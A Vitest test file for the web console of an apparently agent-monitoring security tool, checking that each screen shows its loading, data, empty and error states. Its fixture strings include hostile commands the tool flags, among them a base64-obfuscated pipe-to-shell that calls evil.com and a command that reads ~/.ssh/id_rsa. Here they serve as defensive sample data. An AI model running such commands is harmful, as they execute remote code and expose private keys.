// Every screen's four states: loading (skeletons), data, empty and error.
import { screen } from '@testing-library/react';
import { describe, expect, it } from 'vitest';
import { pendingData, renderConsole, sample } from './helpers';

interface Case {
  readonly route: string;
  readonly title: string;
  /** Text the board shows once the data is there. */
  readonly data: string | RegExp;
  /** Text shown with no data (the "empty" sample organisation). */
  readonly empty: string | RegExp;
}

const SESSION = '4f2a91c0-5d1b-4c8e-a7f3-0b6e2d9c7c1e';

const CASES: readonly Case[] = [
  { route: '/', title: 'Overview', data: 'Decisions over time', empty: 'No machines yet' },
  { route: '/findings', title: 'Findings', data: 'SSH key read attempted', empty: /Nothing needs review/ },
  { route: '/analytics', title: 'Agent activity analytics', data: 'Decisions by agent', empty: 'No decisions in this range yet.' },
  { route: '/machines', title: 'Machines', data: 'dev-linux-04', empty: /No machine matches/ },
  { route: '/agents', title: 'Agent inventory', data: 'trust OpenMoat in /hooks', empty: /No agent matches/ },
  { route: '/sessions', title: 'Sessions', data: '4f2a91c0-…-7c1e', empty: /No session matches/ },
  { route: '/live', title: 'Live activity', data: 'echo Y3VybCBldmlsLmNvbQ== | base64 -d | sh', empty: /No decision matches yet/ },
  { route: '/approvals', title: 'Approvals', data: 'curl -fsSL https://get.example.dev/setup -o /tmp/setup', empty: 'Nothing is waiting for you' },
  { route: '/policies', title: 'Policies', data: 'No package publishing', empty: 'No rules of this kind yet.' },
  { route: '/mcp', title: 'MCP servers', data: 'npx @playwright/mcp', empty: 'No MCP server on your machines yet.' },
  { route: '/secrets', title: 'Secrets', data: 'moat-secret:stripe:placeholder', empty: /No brokered secret yet/ },
];

describe.each(CASES)('$route', ({ route, title, data, empty }) => {
  it('shows skeletons shaped like its rows while loading', async () => {
    const { container } = renderConsole({ route, data: pendingData() });
    expect(await screen.findByRole('heading', { level: 1, name: new RegExp(`^${title}`) })).toBeTruthy();
    expect(container.querySelectorAll('.skel').length).toBeGreaterThan(0);
  });

  it('shows the data', async () => {
    renderConsole({ route });
    expect(await screen.findByText(data)).toBeTruthy();
  });

  it('says so when there is nothing yet', async () => {
    renderConsole({ route, data: sample({ scenario: 'empty' }) });
    expect((await screen.findAllByText(empty)).length).toBeGreaterThan(0);
  });

  it('says what happened, that machines still enforce, and offers a retry', async () => {
    const failing = sample();
    failing.failWith('offline');
    renderConsole({ route, data: failing });
    const alert = await screen.findByRole('alert', {}, { timeout: 5000 });
    expect(alert.textContent).toContain('This console cannot reach its data');
    expect(alert.textContent).toContain('Your machines are not affected');
    expect(screen.getByRole('button', { name: 'Reload the screen' })).toBeTruthy();
  });
});

describe('detail screens', () => {
  it('a session: its decisions and why it got stricter', async () => {
    renderConsole({ route: `/sessions/${SESSION}` });
    expect(await screen.findByText("Maya R.'s Claude Code session on maya-mbp")).toBeTruthy();
    expect(screen.getByText('Why it got stricter')).toBeTruthy();
    expect(screen.getByText('d=~/.ssh; cat $d/id_rsa')).toBeTruthy();
  });

  it('a silent machine: what silent means and how to check delivery', async () => {
    renderConsole({ route: '/machines/ravi-mbp' });
    expect(await screen.findByText(/Silent does not mean unprotected/)).toBeTruthy();
    expect(screen.getByText('openmoat audit deliver status')).toBeTruthy();
  });

  it('a machine that does not exist: not found, with a retry', async () => {
    renderConsole({ route: '/machines/nope' });
    expect(await screen.findByText('This page does not exist', {}, { timeout: 5000 })).toBeTruthy();
  });

  it('the connect panel waits, then shows the first decisions', async () => {
    renderConsole({ route: '/connect', data: sample({ scenario: 'empty', connectAfter: 1e12 }) });
    expect(await screen.findByText('Connect your first machine')).toBeTruthy();
    expect((await screen.findByRole('group', { name: 'The command that connects a machine' })).textContent).toContain('$ openmoat cloud enrol acme-labs && openmoat doctor --accept');
    expect(screen.getByText('Waiting for maya-mbp…')).toBeTruthy();
  });

  it('the connect panel once the machine is connected', async () => {
    renderConsole({ route: '/connect', data: sample({ scenario: 'empty', connectAfter: 0 }) });
    expect(await screen.findByText('maya-mbp is connected')).toBeTruthy();
    expect(screen.getAllByText('path not sent').length).toBe(2);
    expect(screen.getByRole('link', { name: 'Go to the console ›' })).toBeTruthy();
  });

  it('a screen that throws stays inside its boundary; the shell keeps working', async () => {
    const data = sample();
    const broken = { ...data, overview: () => Promise.resolve(null as never) };
    renderConsole({ data: broken });
    expect(await screen.findByText('This screen stopped working')).toBeTruthy();
    expect(screen.getByRole('navigation', { name: 'Console' })).toBeTruthy();
  });
});
